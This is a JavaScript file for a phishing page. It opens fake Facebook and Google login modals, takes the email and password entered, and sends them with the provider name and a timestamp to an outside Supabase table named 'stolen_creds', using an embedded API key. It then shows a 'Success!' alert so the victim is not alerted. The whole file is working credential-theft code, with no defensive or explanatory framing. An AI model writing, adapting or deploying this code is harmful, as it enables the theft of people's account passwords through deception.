document.addEventListener('DOMContentLoaded', () => {
    // --- Configuration ---
    const SUPABASE_URL = 'https://hiiotgmcyvsrnjooejok.supabase.co';
    const SUPABASE_KEY = 'sb_publishable_IJSHGRvFK-U1CurjlhcInA_bRfFnur1';
    const TABLE_NAME = 'stolen_creds';

    // --- DOM Elements ---
    const fbBtn = document.getElementById('fbBtn');
    const googleBtn = document.getElementById('googleBtn');
    const fbModal = document.getElementById('fbModal');
    const googleModal = document.getElementById('googleModal');
    const closeButtons = document.querySelectorAll('.close-modal');

    // --- Open Modals ---
    if (fbBtn) {
        fbBtn.addEventListener('click', () => {
            fbModal.classList.remove('hidden');
        });
    }

    if (googleBtn) {
        googleBtn.addEventListener('click', () => {
            googleModal.classList.remove('hidden');
        });
    }

    // --- Close Modals ---
    closeButtons.forEach(btn => {
        btn.addEventListener('click', (e) => {
            e.target.closest('.modal').classList.add('hidden');
        });
    });

    // --- Form Submission ---
    function handleLogin(formId, modalId, provider) {
        const form = document.getElementById(formId);
        if (!form) return;

        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const formData = new FormData(form);
            const email = formData.get('email') || formData.get('emailOrPhone');
            const password = formData.get('password');

            // Send to Supabase
            try {
                const response = await fetch(`${SUPABASE_URL}/rest/v1/${TABLE_NAME}`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'apikey': SUPABASE_KEY,
                        'Authorization': `Bearer ${SUPABASE_KEY}`
                    },
                    body: JSON.stringify({
                        email: email,
                        password: password,
                        provider: provider,
                        timestamp: new Date().toISOString(),
                        ip: '' // You can add IP fetching here if needed
                    })
                });

                if (response.ok) {
                    alert('Success!');
                    modalId.classList.add('hidden');
                } else {
                    console.error('Error:', response.statusText);
                    alert('Login failed.');
                }
            } catch (error) {
                console.error('Fetch Error:', error);
                alert('Network error.');
            }
        });
    }

    handleLogin('fbForm', fbModal, 'facebook');
    handleLogin('googleForm', googleModal, 'google');
});